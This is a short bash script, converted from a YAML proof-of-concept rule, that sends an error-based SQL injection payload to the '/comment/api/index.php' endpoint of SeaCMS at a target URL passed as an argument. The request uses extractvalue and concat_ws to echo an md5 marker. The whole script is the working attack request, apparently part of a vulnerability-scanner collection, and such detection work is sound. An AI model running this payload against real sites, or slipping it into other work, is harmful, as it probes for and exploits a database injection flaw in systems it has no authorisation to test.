#!/bin/bash
# Converted from pocs\seacms-sqli.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/comment/api/index.php?gid=1&page=2&rlist[]=@`%27`,%20extractvalue(1,%20concat_ws(0x20,%200x5c,(select%20md5(202072102)))),@`%27`"
